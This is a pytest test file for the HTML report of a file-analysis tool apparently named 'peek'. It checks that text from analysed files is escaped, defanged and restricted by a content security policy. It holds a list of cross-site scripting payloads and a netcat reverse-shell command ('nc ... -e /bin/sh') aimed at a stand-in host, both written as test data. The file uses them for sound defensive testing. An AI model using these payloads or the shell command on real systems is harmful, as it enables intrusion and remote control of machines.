"""The most important question here: can something from a file become a part of the page?"""

import base64
import hashlib
import random
import re
from dataclasses import replace
from html.parser import HTMLParser

import pytest
from samples import DEMO, dice, elf, pe, windows_program

from peek import webpage
from peek.capabilities import Capability
from peek.disguise import Finding
from peek.report import as_text, examine
from peek.webpage import Html, as_html, make_card, tag

HOSTILE = [
    "<script>alert(1)</script>",
    "</td></tr></table></article><img src=x onerror=alert(1)>",
    '" onload="alert(1)',
    "' onmouseover='alert(1)",
    "</title><script>alert(1)</script>",
    "</svg><style>*{display:none}</style>",
    "<!--",
    "--><b>",
    "<![CDATA[",
    "&lt;script&gt;",
    "javascript:alert(1)",
    "{0.__class__}",
]


class Page(HTMLParser):
    """Splits a page the way a browser does, into its elements and its text."""

    def __init__(self, page):
        super().__init__()
        self.elements = []  # everything except text: tags, attributes, comments
        self.text = []
        self.feed(page)
        self.close()

    def handle_starttag(self, name, attributes):
        self.elements.append((name, attributes))

    def handle_endtag(self, name):
        self.elements.append(f"/{name}")

    def handle_data(self, data):
        if data.strip():
            self.text.append(data.strip())

    def handle_comment(self, data):
        self.elements.append(f"comment {data}")

    def handle_decl(self, data):
        self.elements.append(f"declaration {data}")

    unknown_decl = handle_pi = handle_comment

    def all(self, name):
        return [dict(e[1]) for e in self.elements if isinstance(e, tuple) and e[0] == name]


def page_of(*names):
    return as_html([make_card(examine(name, name, DEMO[name])) for name in names], [])


def poisoned(text):
    """A page with this text in every place where a file, or a hijacked process, could write it."""
    report = examine("a", "a", DEMO["service.exe"])
    clipboard = Capability("read the clipboard", text, [text, text])
    report = replace(
        report,
        file=text,
        capabilities=[clipboard, Capability(text, text, [text])],
        findings=[Finding("packed", text, text), Finding("packed", "T1027.002", text)],
        problems=[text],
        pe=replace(report.pe, role=text, machine=text, entry_section=text, imphash=text),
    )
    return as_html([make_card(report)], [(text, text)])


@pytest.mark.parametrize("text", HOSTILE)
def test_hostile_text_stays_text(text):
    page = Page(poisoned(text))
    assert page.elements == Page(poisoned("x")).elements
    assert text in page.text


def test_random_text_never_changes_the_structure():
    expected = Page(poisoned("x")).elements
    pieces = ["<", ">", "/", "'", '"', "&", "=", "!", "-", "--", "]", "\\", " ", "\n", "\0"]
    pieces += ["script", "style", "svg", "&lt;", "&#60;", "\u202e", "\ufeff", "+ADw-", "\udcff"]
    chance = random.Random(3)  # noqa: S311  always the same text, not a secret
    for _ in range(300):
        text = "".join(chance.choices(pieces, k=chance.randint(1, 12)))
        assert Page(poisoned(text)).elements == expected, repr(text)


def test_hostile_names_in_a_real_file():
    evil = "<img src=x onerror=alert(1)>"
    windows = windows_program([("<b>", "rwx", b"\xc3")], imports={evil: [evil]})
    linux = elf(libraries=[evil], imports=[evil, "ptrace"], exports=[evil], loader=evil)
    cards = [make_card(examine(evil, evil, data)) for data in (windows, linux, evil.encode())]
    page = Page(as_html(cards, [(evil, "not a normal file")]))
    assert page.all("img") == page.all("b") == page.all("script") == []
    assert len(page.all("article")) == 3
    assert sum(evil in text for text in page.text) >= 10


def test_only_ascii_and_no_hidden_characters():
    name = "\u062a\u202egnp.exe\x1b[2J\x9b\n"
    page = as_html([make_card(examine(name, name, pe()))], [(name, "x")])
    assert page.isascii() and "\x1b" not in page
    texts = " ".join(Page(page).text)
    assert r"\u202egnp.exe\x1b[2J\x9b\n" in texts and "\u062a" in texts
    assert "\u202e" not in texts


def test_the_policy_forbids_everything_except_the_own_style():
    page = page_of("invoice.pdf.exe")
    (policy,) = [meta["content"] for meta in Page(page).all("meta") if "http-equiv" in meta]
    (style,) = re.findall(r"<style>(.*?)</style>", page, re.S)
    fingerprint = base64.b64encode(hashlib.sha256(style.encode()).digest()).decode()
    assert policy == (
        f"default-src 'none'; style-src 'sha256-{fingerprint}'; base-uri 'none'; form-action 'none'"
    )
    # The policy counts only from its place on. So nothing from a file may stand before it.
    assert page.index("Content-Security-Policy") < page.index("<style>") < page.index("invoice")
    assert "style=" not in page and "url(" not in page


def test_the_only_links_go_to_mitre():
    names = [name for name in DEMO if name != "notes.txt"]
    page = Page(page_of(*names))
    links = [link["href"] for link in page.all("a")]
    assert "https://attack.mitre.org/techniques/T1036/007/" in links
    assert "https://attack.mitre.org/techniques/T1490/" in links
    other = [link for link in links if not link.startswith("https://attack.mitre.org/techniques/T")]
    assert other == [f"#file-{number}" for number in range(1, len(names) + 1)]
    assert other == [f"#{article['id']}" for article in page.all("article")]


@pytest.mark.parametrize(
    "technique",
    [
        "",
        "T1",
        "T1036.7",
        "T1036/../../evil",
        "javascript:alert(1)",
        "T1036\n",
        "T\u0661\u0660\u0663\u0666",
        "xT1036",
    ],
)
def test_a_false_technique_is_no_link(technique):
    report = replace(examine("a", "a", b"abc"), findings=[Finding("packed", technique, "evidence")])
    links = Page(as_html([make_card(report)], [])).all("a")
    assert links == [{"href": "#file-1"}]


def test_no_address_can_be_copied_from_the_page_and_opened():
    url = "http://a.example/b"
    data = elf(libraries=[url], imports=[url]) + b"nc http://a.example/b -e /bin/sh"
    text = " ".join(Page(as_html([make_card(examine("a", "a", data))], [])).text)
    assert text.count("hxxp[://]a[.]example/b") >= 4
    assert "a.example" not in text


def test_the_page_has_everything_from_the_text_report():
    report = examine("service.exe", "service.exe", DEMO["service.exe"])
    page = Page(as_html([make_card(report)], []))
    lines = as_text(report).splitlines()[1:]
    assert len(page.all("dt")) == len(page.all("dd")) == len(lines)
    for line in lines:
        assert line[2:20].strip() in page.text
        assert re.sub(r"  +", " ", line[20:]) in [re.sub(r"  +", " ", it) for it in page.text]


def test_every_reason_has_its_points_and_its_evidence():
    report = examine("invoice.pdf.exe", "invoice.pdf.exe", DEMO["invoice.pdf.exe"])
    text = "|".join(Page(as_html([make_card(report)], [])).text)
    assert "75 of 100, high|Points|Reason|Evidence|ATT&CK|40|hidden_extension|Windows hides" in text
    assert (  # a rule with two places is one reason
        "|15|packed|CODE0 is for code, but it is empty in the file"
        "|CODE1 is for code, but parts of it are compressed or encrypted|T1027.002|10|" in text
    )
    text = "|".join(Page(page_of("service.exe")).text)
    assert "|15|write code into another process and start it|WriteProcessMemory, Create" in text


def test_a_file_without_a_finding():
    page = Page(page_of("notes.txt"))
    text = "|".join(page.text)
    assert "1 file: 1 nothing found" in text
    assert "It cannot say that a file is harmless" in text
    assert "0 of 100, nothing found|The whole report" in text
    assert "Points" not in text


def test_a_report_that_is_not_complete():
    text = "|".join(Page(as_html([make_card(examine("a", "a", pe()[:100]))], [])).text)
    assert "at least 0 of 100, unknown|Problem: this Windows program is damaged" in text


def test_a_file_that_was_not_read():
    page = Page(as_html([], [("a.exe", "the process crashed")]))
    text = "|".join(page.text)
    assert "1 file: 1 not read" in text
    assert "Not read|File|Reason|a.exe|the process crashed" in text
    assert page.all("article") == [] and "Files" not in page.text


def card(points, level="low"):
    empty = make_card(examine(f"{level} {points}", "a", b"abc"))
    return replace(empty, score=replace(empty.score, points=points, level=level))


def test_every_element_is_known_and_has_its_style():
    # A mistake such as <tdd> or class="hihg" gives no error, only an ugly page.
    names = [*DEMO, "damaged"]
    data = DEMO | {"damaged": pe()[:100]}
    cards = [make_card(examine(name, name, data[name])) for name in names]
    page = as_html(cards, [("a", "b")])
    elements = {element[0] for element in Page(page).elements if isinstance(element, tuple)}
    assert elements == {
        *("html", "head", "meta", "title", "style", "body", "header", "section", "article"),
        *("h1", "h2", "p", "a", "table", "tr", "th", "td", "dl", "dt", "dd", "details", "summary"),
        *("figure", "figcaption", "svg", "rect"),
    }
    used = {name for names in re.findall(r' class="([^"]*)"', page) for name in names.split()}
    unstyled = {"nothing", "normal"}  # they look like the rest
    assert used == {"high", "medium", "low", "unknown", "quiet", "points", "level", "long"} | {
        "random",
        *unstyled,
    }
    for name in used - unstyled:
        assert f".{name}" in webpage._STYLE
    svg = Page(page).all("svg")[0]
    assert (svg["preserveaspectratio"], svg["aria-hidden"]) == ("none", "true")


def test_the_titles_of_the_page():
    report = make_card(examine("a.pdf.exe", "a.pdf.exe", pe()[:100]))
    text = "|".join(Page(as_html([report], [("b", "c")])).text)
    assert "|peek report|2 files: 1 not read, 1 unknown|The score says which file" in text
    assert re.search(r"Created \d{4}-\d\d-\d\d \d\d:\d\d UTC by peek [\d.]+\.\|Not read\|", text)
    assert (
        "|Not read|File|Reason|b|c|Files|Score|Level|File|Reasons"
        "|40|unknown|a.pdf.exe|hidden_extension|1. a.pdf.exe|at least 40 of 100, unknown"
        "|Points|Reason|Evidence|ATT&CK|40|hidden_extension|Windows hides .exe" in text
    )


def test_the_order_of_the_files():
    cards = [
        *(card(0, "nothing found"), card(5), card(25), card(30, "medium"), card(40, "unknown")),
        *(card(0, "unknown"), card(60, "high"), card(100, "high")),
    ]
    page = Page(as_html(cards, []))
    files = [text for text in page.text if re.match(r"\d\. ", text)]
    assert files == [
        *("1. high 100", "2. high 60", "3. unknown 40", "4. unknown 0", "5. medium 30"),
        *("6. low 25", "7. low 5", "8. nothing found 0"),
    ]
    assert "8 files: 2 high, 2 unknown, 1 medium, 2 low, 1 nothing found" in page.text


def test_too_many_files(monkeypatch):
    # An attacker can put 100,000 harmless files into an archive, to hide one.
    monkeypatch.setattr(webpage, "MOST_FILES", 2)
    cards = [card(0, "nothing found"), card(5), card(5), card(70, "high")]
    page = Page(as_html(cards, [("a", "x"), ("b", "x"), ("c", "x")]))
    assert len(page.all("article")) == 2
    assert "1. high 70" in page.text and "a" in page.text and "c" not in page.text
    assert "7 files: 3 not read, 1 high, 2 low, 1 nothing found" in page.text
    assert "3 files are not on this page. They are in --format json" in page.text
    assert "not on this page" not in as_html(cards[:2], [("a", "x")])


def test_too_many_strings(monkeypatch):
    # The text report shows all of them, because somebody asked for them. A browser would stop.
    monkeypatch.setattr(webpage, "MOST_STRINGS", 2)
    report = examine("a", "a", b"text\0" * 5, shortest=4)
    page = Page(as_html([make_card(report)], []))
    assert page.text.count("string") == 3
    assert "and 3 more, see --format json" in page.text
    assert as_text(report).count("\n  string ") == 5


def test_the_picture_of_the_entropy():
    page = Page(as_html([make_card(examine("a", "a", bytes(4096) + dice(4096)))], []))
    bars = page.all("rect")
    assert [bar["class"] for bar in bars] == ["normal"] * 4 + ["random"] * 4
    assert (bars[0]["height"], bars[0]["y"]) == ("0.0", "8.0")
    assert all(float(bar["height"]) + float(bar["y"]) == 8 for bar in bars)
    assert [bar["x"] for bar in bars] == [str(number) for number in range(8)]
    assert page.all("svg")[0]["viewbox"] == "0 0 8 8"
    assert "how random each of the 8 parts of the file is, from 0 to 8" in " ".join(page.text)
    # One bar for the whole file says nothing.
    assert "<svg" not in page_of("notes.txt")
    assert "<svg" in as_html([make_card(examine("a", "a", bytes(2048)))], [])


def test_tag_trusts_only_what_it_built():
    assert tag("p", "<b>", tag("i", "&")) == "<p>&lt;b&gt;<i>&amp;</i>\n</p>\n"
    assert tag("p", class_='"x"') == '<p class="&quot;x&quot;"></p>\n'
    # A joined text is no Html any more, so a mistake looks ugly and is not dangerous.
    assert tag("p", tag("i") + "<b>") == "<p>&lt;i&gt;&lt;/i&gt;\\n&lt;b&gt;</p>\n"
    assert isinstance(tag("p"), Html)
